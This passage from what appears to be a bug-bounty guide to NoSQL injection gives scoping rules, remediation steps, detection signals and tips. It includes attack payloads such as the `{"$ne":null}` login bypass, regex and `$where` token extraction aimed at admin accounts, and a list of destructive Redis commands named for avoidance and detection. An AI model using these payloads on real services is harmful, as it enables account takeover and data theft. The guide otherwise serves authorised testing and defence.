  you. One loop per account.
- **The extraction is unbounded.** Hand the budget to `blind-oracle-harness`; a partial prefix is
  valid proof when the program accepts it.
- **The only proof is destructive.** `$out`, `REPLICAOF`, `CONFIG SET` plus `SAVE`, `MODULE LOAD`
  and `FLUSHALL` are not PoC steps. Prove the read primitive and stop.
- **The exposed store is the finding.** An unauthenticated Elasticsearch or Firebase answers a
  data-exposure bug; an injection claim needs a query you changed.
- **The session is invalid downstream.** Record the difference, do not report a bypass.

## Remediation and detection engineering

- Cast every scalar at the handler boundary (`String(req.body.username)`) before the query.
- Disable object building from untrusted input: `express.urlencoded({extended:false})`,
  `express.json({strict:true})`, and reject bodies whose values are not the expected type.
- Add `express-mongo-sanitize` as defence in depth, never as the only control.
- Forbid operator keys in user filter JSON with a field and operator allowlist; never pass a client
  object into `find()` or an aggregation pipeline.
- Run the database user with least privilege, and disable server-side JavaScript (`$where`,
  `$function`) plus inline Elasticsearch scripting.

Detection: a `$` operator in a request-derived query field; a failure then a success for the same
account with a different body shape; many requests with tiny prefix differences; Elasticsearch
bodies carrying a query override, script fields, or `_source` arrays; CouchDB `_temp_view` and
design-document writes; Redis `CONFIG`, `REPLICAOF`, `MODULE`, `FLUSHALL` from an app host.
## Summary

NoSQL injection trades SQL tautologies for JSON operators and server-side JavaScript. Probe login
endpoints with `{"$ne":null}` first, escalate to regex extraction once operator injection is
confirmed, and fingerprint the database from error messages. Reset and verify endpoints are the
highest-value sinks because `findOne({token})` is a direct path to account takeover; the chains to
Critical are blind extraction, admin feature abuse, and a write primitive through Redis.

## Pro tips

1. GraphQL resolvers passing `where:` to Mongoose are the highest-density ground in 2025-2026.
2. Combine a role predicate with extraction in `$where`
   (`this.roles.includes('admin') && /^A/.test(this.token)`) to target high-value documents.
3. When one method has a type guard and its sibling does not, the gap is the bug; asymmetric
   defence is a reliable signal.
